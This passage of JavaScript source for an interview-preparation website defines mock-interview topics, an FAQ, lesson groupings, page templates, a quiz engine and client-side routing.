 tip:'Answer with an example from a real feature, such as a login or a payment. “I’d test the limits” is weak. “I’d try 17, 18, 60 and 61” is strong.'},
{id:'javascript-mock-interview',n:'JavaScript',mods:['js'],title:'JavaScript Mock Interview: Free Voice Practice',desc:'Answer JavaScript interview questions out loud: closures, this, promises and the event loop, at junior, mid or senior level. Free, with no sign-up.',
 p:'Closures, this, promises and the event loop come up in almost every JavaScript round. Most people recognise the right answer when they read it. Saying it from nothing is different.',
 tip:'Define the idea in one sentence before any detail: “A closure is a function that remembers the variables around it.” Then give a use.'},
{id:'react-mock-interview',n:'React',mods:['react'],title:'React Mock Interview: Free Voice Practice with a Score',desc:'Free React mock interview by voice: hooks, effects, rendering, state and performance questions from junior to senior. See how close your answers were.',
 p:'React interviewers push past “what is a hook” quickly. They ask why something rendered again, when an effect is the wrong tool, and how you’d make a slow list fast.',
 tip:'Talk about rendering in terms of cause: “The parent rendered, so the child did too.” It shows that you understand the model, not only the API.'},
{id:'angular-mock-interview',n:'Angular',mods:['angular'],title:'Angular Mock Interview: Free Voice Practice',desc:'Practice Angular interview questions by voice: signals, change detection, dependency injection, RxJS and forms, for junior to senior. Free and timed.',
 p:'Angular rounds cover a wide area: components, signals, change detection, dependency injection and RxJS. Teams with older apps also ask how you’d move them forward.',
 tip:'Say which version you mean. Signals and standalone components changed many answers, and naming the version shows that you keep up.'},
{id:'nodejs-mock-interview',n:'Node.js',mods:['nodejs'],title:'Node.js Mock Interview: Free Voice Practice',desc:'Take a Node.js mock interview out loud: event loop, streams, scaling, security and APIs, from junior to senior. Free, timed and scored at the end.',
 p:'Expect the event loop first, then streams, errors, scaling and security. The follow-through is usually production: what happens under load, and how you’d find out.',
 tip:'When you explain the event loop, name one thing that blocks it, such as a large JSON.parse. Interviewers listen for that.'},
{id:'python-mock-interview',n:'Python',mods:['python'],title:'Python Mock Interview: Free Voice Practice',desc:'Free Python mock interview by voice: mutability, decorators, generators, the GIL and async questions, from junior to senior, with a score for each answer.',
 p:'Python questions look simple and go deep: why a default list keeps its values, what a decorator really returns, and when threads help in spite of the GIL.',
 tip:'Use the words “name” and “object” instead of “variable” when you explain mutability. It makes the answer shorter and correct.'},
{id:'kubernetes-mock-interview',n:'Kubernetes',mods:['kubernetes'],title:'Kubernetes Mock Interview: Free Voice Practice',desc:'Practice Kubernetes interview questions by voice: probes, rollouts, networking, scaling and troubleshooting, for junior to senior DevOps roles. Free.',
 p:'Kubernetes interviews are mostly stories about things that broke: a pod that won’t start, a rollout that drops requests, a node that’s full.',
 tip:'For any broken pod, say “describe, then logs, then events” before you guess. A method beats a lucky answer.'},
{id:'aws-mock-interview',n:'AWS',mods:['aws'],title:'AWS Mock Interview: Free Voice Practice Online',desc:'Free AWS mock interview by voice: IAM, VPC, compute, storage, serverless and design questions, from junior to senior, with a timer and a score.',
 p:'AWS rounds go from IAM and VPC basics to designing something that survives a zone going down. You’re judged on why you picked a service as much as on which one.',
 tip:'End every design answer with the trade-off: cost, effort or limits. It’s often the question they were about to ask.'},
{id:'selenium-mock-interview',n:'Selenium',mods:['selenium'],title:'Selenium Mock Interview: Free Voice Practice',desc:'Practice Selenium interview questions out loud: waits, locators, TestNG, Grid and flaky tests, for automation testers and SDETs. Free, no sign-up.',
 p:'Waits, locators and flaky tests decide most Selenium rounds. Interviewers want to know whether you’ve kept a real suite alive, not only written one test.',
 tip:'If you mention Thread.sleep, say why you’d replace it and with which wait. It’s the most common trap in the round.'}];
const mockTopic=id=>MOCKS.find(k=>!k.track&&k.mods[0]===id),mockUrl=id=>{const k=mockTopic(id);return k?k.id:'mock-interview';};
MOCKS.forEach(k=>{PAGES[k.id]={h:k.n+' mock interview',title:k.title,desc:k.desc,mock:k};});
Object.assign(PAGES['mock-interview'],{title:'Free Mock Interview Practice with Voice, No Sign-up',mock:{},desc:'Free mock interview practice for developers, DevOps and QA: questions are asked aloud, you answer by voice, and you get a score and feedback. No sign-up.'});
const MOCK_FAQ=[
['Is the mock interview free?','Yes. There’s no sign-up, no payment and no limit on how many interviews you take.'],
['Does it use AI?','No. Your browser reads the questions aloud and turns your speech into text. The page then compares your words with the written answers on this site. It looks for the ideas and terms that matter, so you don’t need to repeat an answer word for word.'],
['Is my voice recorded?','Not by this site. Some browsers, such as Chrome, send the audio to their own speech service to turn it into text. Your answers never reach this site, and only your scores are kept in your browser.'],
['Which browsers work?','Chrome, Edge and Safari can turn speech into text. In other browsers the questions are still read aloud, and you type your answers.'],
['How long does an interview take?','You choose 30 minutes, 45 minutes or 1 hour. That’s about 10, 15 or 20 questions. You can end it at any time and still see your results.'],
['How is the score worked out?','Each answer is compared with the model answer for that question. You see which points you covered and which you missed, and you can correct the score if a good answer was worded differently.']];
// What the interview panel shows before the app has started. The app draws the same thing.
const mockFirst=()=>`<div class="iv-set first"><div class="iv-ps"><section class="gl iv-lvp"><h2>First, pick your level</h2><div class="iv-lv" role="group" aria-label="Level">${[['j','Junior','0 to 2 years','Core ideas, definitions and simple tasks.'],['m','Mid-level','2 to 5 years','How things work, trade-offs and common problems.'],['s','Senior','5 years or more','Design, scale, and situations without one right answer.']].map(([k,n,y,t])=>`<button data-lvl="${k}" aria-pressed="false"><b>${n}</b><span>${y}</span><small>${t}</small></button>`).join('')}</div></section></div></div>`;
const mockLinks=(x,not)=>`<ul class="mk-l">${MOCKS.filter(k=>k.id!==not).map(k=>`<li><a href="${x.H(k.id)}" style="--mc:${x.MC(k.mods[0])}">${k.n}<span class="vh"> mock interview</span></a></li>`).join('')}</ul>`;
function mockPageHTML(x,id){const e=x.esc,k=PAGES[id].mock,top=!!k.id,q=(typeof MOCK_Q!=='undefined'&&MOCK_Q[id])||[],names=top?k.mods.map(m=>x.M.find(y=>y.id===m)):[];
  return `<header class="lhead">${top?`<nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><a href="${x.H('mock-interview')}">Mock interview</a><span>/</span><span>${k.n}</span></nav>`:''}<h1>${PAGES[id].h}</h1><p class="lead">${top?`${k.p}`:'Hear each question, answer it with your voice, and find out at the end how close you were and how you sounded. Free, with no sign-up.'}</p></header>
  <div class="sec"><div id="mock">${mockFirst()}</div>
  <div class="mk-i">${top?`<section class="gl"><h2>${k.n} questions you could get</h2><p>A few from the interview. Say an answer out loud before you open the lesson.</p><div class="mk-q">${[['j','Junior'],['m','Mid-level'],['s','Senior']].map(([l,n])=>{const a=q.filter(y=>y[0]===l);return a.length?`<div><h3>${n}</h3><ul>${a.map(y=>`<li><a href="${x.H(y[2])}">${e(y[1])}</a></li>`).join('')}</ul></div>`:'';}).join('')}</div><p class="mk-more">${names.map(m=>`<a href="${x.H('questions-'+m.id)}">All ${e(m.title)} questions with answers</a>`).join('')}</p></section>
  <section class="gl mk-tip"><h2>One thing that lifts your answers</h2><p>${k.tip}</p></section>`:''}
  <section class="gl"><h2>How it works</h2><ol class="mk-s"><li><h3>Choose</h3><p>Pick junior, mid-level or senior, then 30, 45 or 60 minutes and your topics.</p></li><li><h3>Speak</h3><p>Each question is read aloud. The microphone opens, and your words appear as you talk. You can type instead.</p></li><li><h3>Review</h3><p>See a score for every answer, the points you missed, and your pace, pauses, filler words and volume.</p></li></ol></section>
  <section class="gl"><h2>${top?'More mock interviews':'Mock interviews by topic'}</h2>${mockLinks(x,id)}</section>
  <section class="gl mk-f"><h2>Questions about the mock interview</h2>${MOCK_FAQ.slice(0,top?4:6).map(([a,b])=>`<details class="iq"><summary><span>${a}</span></summary><div class="prose"><p>${b}</p></div></details>`).join('')}</section></div></div>`;}
// A line at the end of a lesson's questions that starts an interview on the same topic.
const sayHTML=(x,m)=>`<div class="say"><span class="say-m">${MICSVG}</span><p><b>Can you say it out loud?</b> Reading an answer is easier than giving one. Take a ${x.esc(m.title)} mock interview with your voice.</p><a class="cta" href="${x.H(mockUrl(m.id))}" data-mock="${m.id}">Start speaking</a></div>`;
const $=(s,r=document)=>r.querySelector(s);
const RMETA=document.querySelector('meta[name="route"]');const PATHMODE=!!RMETA;
const BASE=(()=>{if(!PATHMODE)return'';const r=RMETA.content;let p=location.pathname.replace(/index\.html$/,'');if(r!=='home')p=p.replace(new RegExp(r.replace(/[-]/g,'\\-')+'/?$'),'');if(!p.endsWith('/'))p+='/';return p;})();
const H=id=>PATHMODE?BASE+(id==='home'?'':id+'/'):'#'+id;
const curId=()=>{if(!PATHMODE)return location.hash.slice(1)||'home';let p=decodeURIComponent(location.pathname).replace(/index\.html$/,'');if(!p.startsWith(BASE))return'home';p=p.slice(BASE.length).replace(/\/$/,'');return p||'home';};
const esc=s=>String(s).replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
const KEY='fe-rev-scores-v1';
let SC={};
try{SC=JSON.parse(localStorage.getItem(KEY)||'{}')||{}}catch(e){SC={}}
const saveSC=()=>{try{localStorage.setItem(KEY,JSON.stringify(SC))}catch(e){}};
const VIZ={};
const ANS={};

const GROUPS={
html:[['Foundations',['html-head','html-parse','html-scripts']],['Accessibility',['html-a11y','html-a11yp','html-attrs']],['Images and media',['html-img','html-media']],['Forms and interactive elements',['html-forms','html-native','html-wc']],['SEO and links',['html-seo']]],
css:[['Cascade and selectors',['css-cascade','css-selectors','css-values']],['Box model and layout',['css-box','css-display','css-stack','css-layout','css-recipes']],['Type and motion',['css-type','css-anim']],['Responsive and at scale',['css-modern','css-responsive','css-arch']]],
js:[['Language core',['js-types','js-scope','js-funcs','js-this','js-objects','js-classes','js-values']],['Asynchronous JavaScript',['js-loop','js-async','js-asyncpat','js-iter']],['Robust code',['js-errors','js-modules','js-memory','js-meta']],['Patterns and interview practice',['js-patterns','js-impl','js-output']]],
browser:[['Network',['br-nav','br-net','br-realtime']],['Rendering',['br-render','br-perf']],['DOM and browser APIs',['br-events','br-dom','br-apis','br-i18n']],['Performance and tooling',['br-vitals','br-bundle','br-workers','br-devtools']]],
security:[['Injection and forgery',['sec-xss','sec-csrf']],['Origins, headers and transport',['sec-cors','sec-csp','sec-more','sec-tls']],['Third-party code',['sec-3p']],['Auth, data and checklist',['sec-auth','sec-privacy','sec-checklist']]],
storage:[['Storage APIs',['st-overview','st-cookies','st-web','st-idb']],['Privacy and partitioning',['st-privacy']],['Architecture',['st-offline','st-where','st-live']]],
caching:[['HTTP and CDN caching',['ca-layers','ca-http','ca-strategy','ca-cdn','ca-hints']],['Service workers',['ca-sw','ca-pwa']],['Application caching',['ca-app','ca-next','ca-memo']]],
react:[['Fundamentals',['re-jsx','re-phases','re-state','re-keys','re-class']],['Hooks in depth',['re-hooks','re-effects','re-refs','re-context','re-morehooks','re-customhooks']],['Rendering and performance',['re-fiber','re-rerender','re-perf','re-suspense']],['Patterns and state',['re-patterns','re-statemgmt','re-redux','re-query','re-router','re-ts']],['Async UI and React 19',['re-concurrent','re-errors','re-forms','re-data','re-react19','re-new']],['Server rendering',['re-rsc','re-next']],['Quality',['re-testing','re-a11y','re-security']],['Interview practice',['re-output','re-machine','re-solved']]],
nextjs:[['Foundations',['nx-intro','nx-routing','nx-navigation','nx-rendering']],['Server and data',['nx-rsc','nx-data','nx-cache','nx-cc']],['Mutations and the server layer',['nx-actions','nx-handlers','nx-errors','nx-auth','nx-security']],['Production',['nx-perf','nx-testing','nx-deploy','nx-upgrade','nx-pages']],['Interview practice',['nx-build','nx-case']]],
angular:[['Components and templates',['ng-basics','ng-comm','ng-directives','ng-templates','ng-styling','ng-lifecycle']],['How Angular updates',['ng-signals','ng-cd','ng-interop']],['Services and data',['ng-di','ng-rxjs','ng-http']],['Building apps',['ng-cli','ng-routing','ng-forms','ng-dynforms','ng-state','ng-cdk']],['Production and older apps',['ng-perf','ng-security','ng-testing','ng-arch','ng-upgrade']],['Interview practice',['ng-output','ng-machine']]],
vue:[['Fundamentals',['vu-basics','vu-reactivity','vu-computed','vu-forms']],['Components',['vu-comm','vu-slots','vu-lifecycle','vu-composables','vu-directives','vu-transition']],['App architecture',['vu-router','vu-pinia','vu-query','vu-async','vu-arch']],['Production and older apps',['vu-perf','vu-render','vu-nuxt','vu-security','vu-testing','vu-options']],['Interview practice',['vu-output','vu-machine']]],
nodejs:[['How Node works',['nd-arch','nd-loop','nd-modules']],['Async and scale',['nd-async','nd-streams','nd-scale']],['Building APIs',['nd-express','nd-rest','nd-auth','nd-db','nd-cache']],['Production',['nd-security','nd-testing','nd-prod']],['Interview practice',['nd-output','nd-machine']]],
python:[['Language core',['py-basics','py-collections','py-functions','py-errors']],['Going deeper',['py-oop','py-decorators','py-iter','py-typing']],['How Python runs',['py-memory','py-gil','py-async']],['Backend with Python',['py-web','py-db','py-testing','py-prod']],['Interview practice',['py-output','py-machine']]],
express:[['Express',['ex-app','ex-middleware','ex-errors','ex-security','ex-structure']],['Fastify',['fs-core']],['Interview practice',['ex-output']]],
nestjs:[['Building blocks',['ns-modules','ns-di']],['The request',['ns-pipeline','ns-validation','ns-auth','ns-interceptors']],['Data and services',['ns-data','ns-micro']],['Testing',['ns-testing']]],
django:[['Core',['dj-request','dj-models','dj-orm','dj-views','dj-auth']],['REST framework',['dj-drf','dj-drfauth']],['In production',['dj-signals','dj-testing']]],
fastapi:[['Core',['fa-params','fa-pydantic','fa-depends','fa-async']],['Real apps',['fa-auth','fa-db','fa-structure']]],
flask:[['Core',['fl-app','fl-context']],['Real apps',['fl-db','fl-testing']]],
linux:[['The system',['lx-files','lx-proc','lx-disk','lx-bash']],['Networking',['lx-ssh','lx-net','lx-web']],['Interview practice',['lx-cmds','lx-trouble']]],
git:[['Core',['gt-core','gt-undo','gt-flow']],['Interview practice',['gt-cases']]],
docker:[['Core',['dk-what','dk-file','dk-run','dk-compose']],['In production',['dk-registry','dk-secure']],['Interview practice',['dk-review','dk-trouble']]],
kubernetes:[['Core',['k8-arch','k8-kubectl','k8-work','k8-net','k8-config']],['In production',['k8-health','k8-scale','k8-secure']],['Delivery and operations',['k8-helm','k8-argo','k8-ops','k8-upgrade']],['Interview practice',['k8-trouble']]],
cicd:[['Pipelines',['ci-pipeline','ci-actions','ci-jenkins','ci-gitlab']],['Releasing safely',['ci-deploy','ci-secure']],['Interview practice',['ci-trouble']]],
aws:[['Foundations',['aw-iam','aw-vpc']],['Services',['aw-compute','aw-edge','aw-storage','aw-data','aw-serverless','aw-ops']],['Interview practice',['aw-design','aw-trouble']]],
azure:[['Foundations',['az-core','az-net']],['Services and delivery',['az-compute','az-devops']],['Interview practice',['az-trouble']]],
terraform:[['Core',['tf-core','tf-state','tf-lang']],['In a team',['tf-modules','tf-build','tf-team']],['Interview practice',['tf-trouble']]],
ansible:[['Core',['an-core','an-vars']],['Larger setups',['an-roles','an-scale']]],
monitoring:[['Signals',['mo-basics','mo-prom','mo-grafana','mo-logs']],['Reliability',['mo-slo','mo-incident','mo-load']]],
devsecops:[['Building safely',['ds-shift','ds-secrets']],['Enforcing and proving',['ds-policy','ds-cloud']]],
'devops-rounds':[['Technical rounds',['dv-cases','dv-design','dv-code']],['Your experience',['dv-talk']]],
'manual-testing':[['Core',['mt-basics','mt-design','mt-cases','mt-bugs']],['In a team',['mt-agile','mt-nonfunc']],['Interview practice',['mt-practice']]],
'api-testing':[['Core',['ap-basics','ap-postman','ap-auto']],['Going deeper',['ap-adv']],['Interview practice',['ap-cases']]],
selenium:[['Core',['sl-core','sl-waits','sl-actions']],['Running tests',['sl-testng','sl-grid']],['Interview practice',['sl-trouble']]],
playwright:[['Core',['pw-core','pw-locators','pw-fixtures']],['Larger suites',['pw-network','pw-ci']],['Interview practice',['pw-move']]],
'test-frameworks':[['Design',['fw-design','fw-bdd','fw-data']],['Language and strategy',['fw-java','fw-strategy']]],
'performance-testing':[['Core',['pf-basics','pf-jmeter','pf-k6']],['Results',['pf-analyse']]],
'sql-testing':[['Queries',['sq-select','sq-joins']],['Testing data',['sq-checks']]],
'mobile-testing':[['Core',['mb-basics','mb-appium']]],
'qa-rounds':[['Technical rounds',['qr-cases','qr-coding','qr-strategy']],['Your experience',['qr-talk']]],
typescript:[['Foundations',['ts-why','ts-basics','ts-objects','ts-narrowing','ts-functions']],['Generics and type-level programming',['ts-generics','ts-mapped','ts-conditional','ts-utility']],['TypeScript in real projects',['ts-boundaries','ts-config']],['Interview practice',['ts-practice']]],
testing:[['Foundations',['te-strategy','te-unit','te-doubles']],['Components and network',['te-network','te-component']],['In the browser',['te-e2e','te-visual']],['Running a suite',['te-practice']]],
tooling:[['Git',['to-git','to-gitteam']],['Dependencies and builds',['to-npm','to-bundlers','to-transpile']],['Quality and delivery',['to-lint','to-cicd','to-release']]],
scenarios:[['Start here',['sc-method']],['Technical situations',['sc-prod','sc-slow','sc-data','sc-forms','sc-react','sc-next','sc-ui']],['People and projects',['sc-team']]],
rounds:[['Algorithms for frontend',['ir-complexity','ir-patterns','ir-trees']],['Machine coding',['ir-otp','ir-explorer','ir-vanilla']],['Conversations',['ir-behaviour','ir-lead']]],
sysdesign:[['The interview',['sd-intro','sd-req']],['Designing the client',['sd-arch','sd-api','sd-state','sd-perf']],['Case studies',['sd-feed','sd-auto','sd-chat','sd-grid']],['Beyond the core design',['sd-cross','sd-scale']]]};
M.forEach(m=>{
  const g=(GROUPS[m.id]||[]).map(([n,ids])=>[n,ids.map(id=>m.secs.find(x=>x.id===id)).filter(Boolean)]);
  const used=new Set(g.flatMap(x=>x[1].map(y=>y.id)));const rest=m.secs.filter(x=>!used.has(x.id));
  if(rest.length)g.push(['More',rest]);
  m.groups=g.filter(x=>x[1].length);m.secs=m.groups.flatMap(x=>x[1]);
  m.secs.forEach((x,i)=>{x.k=m.n+'.'+(i+1);});
});
const MCOL={html:'#a56007',css:'#3a67e7',js:'#6b7702',browser:'#0d7f6d',security:'#944ed4',storage:'#008249',caching:'#d02e68',react:'#097a9f',nextjs:'#8852db',angular:'#d4312d',vue:'#08815b',sysdesign:'#886e00',typescript:'#5063e8',testing:'#497e08',tooling:'#ae5b00',rounds:'#b93ca9',scenarios:'#117d83',nodejs:'#208304',python:'#0572cd',express:'#047b93',nestjs:'#d32d54',django:'#068064',fastapi:'#007e7e',flask:'#757508',linux:'#7f7207',docker:'#0175bc',kubernetes:'#685de6',cicd:'#cc307b',aws:'#8f6b02',terraform:'#b240b5',monitoring:'#c34a02',git:'#b75404',ansible:'#d33507',azure:'#156ce5',devsecops:'#0c7f75','devops-rounds':'#9d4acc','manual-testing':'#d42e43','api-testing':'#956909',selenium:'#058333',playwright:'#057c8b','test-frameworks':'#7858e2','performance-testing':'#c6348d','sql-testing':'#0878ad','mobile-testing':'#a845c2','qa-rounds':'#9b6607'};const MC=id=>MCOL[id]||'var(--acc)';
const OPEN=new Set();let RENDERED=null;
const CHEV='<svg width="14" height="14" viewBox="0 0 16 16" aria-hidden="true"><path d="M6 3l5 5-5 5" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/></svg>';
function sideNav(cur){
  // The sidebar shows the subject you're in, grouped the same way as the homepage.
  // Outside a subject it only lists the subjects.
  const T=trackOf(cur)||TRACKS.find(t=>t.id===cur),list=T?[T]:[];
  const mod=m=>{const op=OPEN.has(m.id),c=m.id===cur,link=(id,t,n)=>`<li><a class="qz" href="${H(id)}" data-l="${id}">${t}<em>${n}</em></a></li>`;
    return `<li class="mod${c?' cur':''}" style="--mc:${MC(m.id)}"><div class="mrow"><a class="mlink" href="${H(m.id)}"${c&&!ACTIVE?' aria-current="page"':''}><span class="dot"></span><span class="rname">${esc(m.title)}</span></a><button class="tog" data-t="${m.id}" aria-expanded="${op}" aria-controls="sub-${m.id}" aria-label="${op?'Collapse':'Expand'} ${esc(m.title)} lessons">${CHEV}</button></div>
    <ul class="sub" id="sub-${m.id}"${op?'':' hidden'}>${m.groups.map(([gn,ls])=>`<li class="grp">${esc(gn)}</li>`+ls.map(x=>`<li><a href="${H(x.id)}" data-l="${x.id}"${VIS.ids.includes(x.id)?' class="seen"':''}>${esc(x.h)}${VIS.ids.includes(x.id)?'<span class="vh"> (opened)</span>':''}</a></li>`).join('')).join('')}<li class="grp">Practice</li>${link('questions-'+m.id,'Interview questions',qCount(m))}${m.cards.length?link('cards-'+m.id,'Flashcards',m.cards.length):''}${link('quiz-'+m.id,'Quiz',SC[m.id]!=null?SC[m.id]+'/'+m.quiz.length:m.quiz.length)}</ul></li>`;};
  $('#route').innerHTML=`<li class="s-home"><a href="${H('home')}">Home</a><a href="${H('mock-interview')}"${cur==='mock-interview'?' aria-current="page"':''} class="sh-m">${MICSVG}Mock interview</a><a href="${H('practice')}"${cur==='practice'?' aria-current="page"':''} class="sh-m sh-c">${CODESVG}Online compiler</a></li>`+list.map(t=>`<li class="s-sub"><a href="${H(t.id)}">${esc(t.title)}</a></li>`+t.groups.map(([g,,ids])=>`<li class="s-grp">${esc(g)}</li>`+ids.map(id=>mod(M.find(m=>m.id===id))).join('')).join('')).join('')+(!T||TRACKS.length>1?`<li class="s-other"><span>${T?'Other subjects':'Subjects'}</span>${TRACKS.filter(t=>t!==T).map(t=>`<a href="${H(t.id)}">${esc(t.title)}</a>`).join('')}</li>`:'');
}
const modPage=m=>moduleHTML(homeX(),m);
function partOf(m,s){const gi=m.groups.findIndex(g=>g[1].includes(s));return [gi,m.groups[gi]];}
function lessonPage(m,s){
  const i=m.secs.indexOf(s),prev=m.secs[i-1],next=m.secs[i+1];const g=partOf(m,s)[1];
  const pv=prev?`<a href="${H(prev.id)}"><span>Previous lesson</span><b>${esc(prev.h)}</b></a>`:`<a href="${H(m.id)}"><span>Back to</span><b>${esc(m.title)} overview</b></a>`;
  const nx=next?`<a href="${H(next.id)}"><span>Next lesson</span><b>${esc(next.h)}</b></a>`:`<a href="${H('quiz-'+m.id)}"><span>Last lesson done</span><b>Take the ${esc(m.title)} quiz</b></a>`;
  const mins=Math.max(2,Math.round((lessonBody(s).replace(/<[^>]+>/g,' ').split(/\s+/).length)/220)),has=s.viz&&s.play?'Interactive visual and playground':s.play?'Live playground':s.viz?'Interactive visual':'';
  return `<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(trackOf(m.id).id)}">${esc(trackOf(m.id).title)}</a><span>/</span><a href="${H(m.id)}">${esc(m.title)}</a><span>/</span><span>${esc(g[0])}</span></nav>
  <h1>${esc(s.h)}</h1><p class="lmeta"><span>Lesson ${i+1} of ${m.secs.length}</span><span>${mins} min read</span>${has?`<span>${has}</span>`:''}</p>
  <div class="lcells prog" aria-hidden="true">${m.secs.map((x,j)=>`<i class="${j===i?'now':VIS.ids.includes(x.id)?'on':''}"></i>`).join('')}</div>${onThisPage(s)}</header>
  <section class="sec" id="${s.id}" ><div class="wrap">${lessonBody(s)}${prRelHTML({H,esc},s.id)}</div></section>
  <nav class="pnav" aria-label="Lesson navigation">${pv}${nx}</nav>`;
}
// Quiz questions are plain text. When one contains a whole snippet, show the snippet as code.
function qText(q){
  const st='(?:console|const|let|var|Promise|setTimeout|user)\\b',fmt=c=>`<pre class="nocopy"><code>${esc(c.trim().replace(/;\s+/g,';\n'))}</code></pre>`;
  let m=q.match(new RegExp('^([^;]{0,80}?\\?)\\s+('+st+'.*;)$'));if(m)return `<p class="qp">${esc(m[1])}</p>${fmt(m[2])}`;
  m=q.match(new RegExp('^('+st+'[^?]*?;)\\s+([^;]+)$'));if(m)return `${fmt(m[1])}<p class="qp">${esc(m[2].replace(/^(inside|prints)/,w=>w[0].toUpperCase()+w.slice(1)))}</p>`;
  return `<p class="qp">${esc(q)}</p>`;
}
const pageHead=(m,last,h1,lead)=>`<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(trackOf(m.id).id)}">${esc(trackOf(m.id).title)}</a><span>/</span><a href="${H(m.id)}">${esc(m.title)}</a><span>/</span><span>${last}</span></nav><h1>${h1}</h1><p class="lead">${lead}</p></header>`;
function quizPage(m){
  const next=trackMods(M,m).next;
  return pageHead(m,'Quiz',esc(m.title)+' quiz',m.quiz.length+' questions, with an explanation after each answer. Your best score is saved.')+`
  <section class="quiz" id="quiz-${m.id}"><div id="qbox"></div></section>
  <nav class="pnav" aria-label="Quiz navigation"><a href="${H(m.id)}"><span>Back to</span><b>${esc(m.title)}</b></a>${next?`<a href="${H(next.id)}"><span>Next topic</span><b>${esc(next.title)}</b></a>`:`<a href="${H('home')}"><span>Back to</span><b>Home</b></a>`}</nav>`;
}
// One question at a time. ANS keeps the answers while the app is open, so leaving and coming back is safe.
function quiz(m){
  const box=$('#qbox');if(!box)return;
  const st=ANS[m.id]||(ANS[m.id]={}),N=m.quiz.length,left=()=>m.quiz.findIndex((q,i)=>st[i]==null);
  let i=left();if(i<0)i=N;
  const draw=foc=>{
    const n=Object.keys(st).length,right=Object.entries(st).filter(([k,v])=>m.quiz[k].a===v).length,dots=`<div class="qdots" role="group" aria-label="Questions">${m.quiz.map((q,k)=>`<button data-j="${k}" class="${st[k]==null?'':st[k]===q.a?'ok':'no'}"${k===i?' aria-current="step"':''} aria-label="Question ${k+1}${st[k]==null?'':st[k]===q.a?', correct':', wrong'}"></button>`).join('')}</div>`;
    if(i<N){const q=m.quiz[i],ans=st[i];
      box.innerHTML=`<div class="qtop"><span>Question ${i+1} of ${N}</span><span>${n?right+' correct':''}</span></div>${dots}<div class="qcard qone">${qText(q.q)}<div class="qopts">${q.o.map((o,oi)=>{let c='qopt';if(ans!=null){if(oi===q.a)c+=' right';else if(oi===ans)c+=' wrong';}return `<button class="${c}" data-q="${i}" data-o="${oi}"${ans!=null?' disabled':''}>${esc(o)}</button>`}).join('')}</div><div class="qend" aria-live="polite">${ans!=null?`<p class="qex"><b>${ans===q.a?'Correct.':'Not quite.'}</b> ${esc(q.e)}</p>`:''}</div><div class="qnav">${i?'<button class="btn" data-j="'+(i-1)+'">Previous</button>':''}${ans!=null?`<button class="cta" data-next>${n===N?'See your result':'Next question'}</button>`:`<button class="btn" data-next>Skip for now</button>`}</div></div>`;
      if(foc){const f=box.querySelector(ans!=null?'.cta':'.qopt');if(f)f.focus({preventScroll:true});}
    }else{const miss=m.quiz.map((q,k)=>[q,k]).filter(([q,k])=>st[k]!==q.a);
      box.innerHTML=`${dots}<div class="qres"><h2 tabindex="-1">${right===N?'All '+N+' correct':'You got '+right+' of '+N}</h2><p>${right===N?'Nothing to revisit here. Move on to the next topic.':'Read the ones you missed below, then try the quiz again.'}${SC[m.id]!=null?` Your best score is ${SC[m.id]} of ${N}.`:''}</p><div class="hero-actions"><button class="cta" id="qretry">Try again</button><a class="cta ghost" href="${H('questions-'+m.id)}">${esc(m.title)} interview questions</a></div></div>${miss.map(([q])=>`<div class="qmiss">${qText(q.q)}<p class="qans">${esc(q.o[q.a])}</p><p class="qex">${esc(q.e)}</p></div>`).join('')}`;
      if(foc){const h=box.querySelector('h2');h.focus({preventScroll:true});}
    }
    if(foc){const y=box.getBoundingClientRect().top;if(y<60)window.scrollBy(0,y-80);}
  };
  const pick=o=>{st[i]=o;if(Object.keys(st).length===N){const r=m.quiz.filter((q,k)=>st[k]===q.a).length;if(SC[m.id]==null||r>SC[m.id]){SC[m.id]=r;saveSC();sideNav(m.id);}}draw(true);};
  const fwd=()=>{if(left()<0)i=N;else{let k=i;do{k=(k+1)%N;}while(st[k]!=null);i=k;}draw(true);};
  // Keys 1 to 4 pick an answer.
  const key=e=>{if(!box.isConnected){document.removeEventListener('keydown',key);return;}if(e.ctrlKey||e.metaKey||e.altKey||/^(INPUT|TEXTAREA|SELECT)$/.test(e.target.tagName)||document.querySelector('#search:not([hidden])'))return;const b=/^[1-9]$/.test(e.key)&&box.querySelectorAll('.qopt')[e.key-1];if(b&&!b.disabled)b.click();};document.addEventListener('keydown',key);
  box.onclick=e=>{const b=e.target.closest('button');if(!b)return;
    if(b.dataset.o)pick(+b.dataset.o);else if(b.dataset.j){i=+b.dataset.j;draw(true);}else if('next' in b.dataset)fwd();
    else if(b.id==='qretry'){for(const k in st)delete st[k];i=0;draw(true);}};
  draw();
}

let ACTIVE=null;
let FIRST_DONE=false;
function route(){
  if(PATHMODE&&location.hash.length>1){const hid=location.hash.slice(1);if(hid==='home'||TRACKS.some(t=>t.id===hid)||M.some(x=>x.id===hid||'quiz-'+x.id===hid||'cards-'+x.id===hid||x.secs.some(y=>y.id===hid))){history.replaceState(null,'',H(hid));}}
  const h=curId();if(!__ready(h))return;
  let m=M.find(x=>x.id===h),les=null,qz=false;
  if(!m){m=M.find(x=>x.secs.some(y=>y.id===h));if(m)les=m.secs.find(y=>y.id===h);}
  if(!m){m=M.find(x=>'quiz-'+x.id===h);if(m)qz=true;}
  let fc=false;if(!m){m=M.find(x=>'cards-'+x.id===h&&x.cards.length);if(m)fc=true;}
  let iqp=false;if(!m){m=M.find(x=>'questions-'+x.id===h);if(m)iqp=true;}
  const info=!m&&PAGES[h]?h:null,sub=!m&&!info&&TRACKS.find(t=>t.id===h),cx=!m&&!info&&!sub&&codeRoute(h);
  if(!m&&!info&&!sub&&!cx&&h!=='home'){if(PATHMODE){history.replaceState(null,'',H('home'));route();}else location.replace('#home');return;}
  if(RENDERED!==h){
    RENDERED=h;document.body.dataset.page=kindOf(M,h);delete document.body.dataset.iv;
    $('#main').style.setProperty('--mc',m?MC(m.id):'var(--acc)');
    $('#main').innerHTML=(info?infoPage(info):cx?codeHTML(cx):sub?subjectHTML(homeX(),sub):!m?home():les?`<div class="doc"><div class="doc-main">${lessonPage(m,les)}</div><aside class="rail" aria-label="On this page"></aside></div>`:iqp?questionsPage(m):qz?quizPage(m):fc?cardsPage(m):modPage(m))+footer(H,h);if(les)markVisit(les.id);
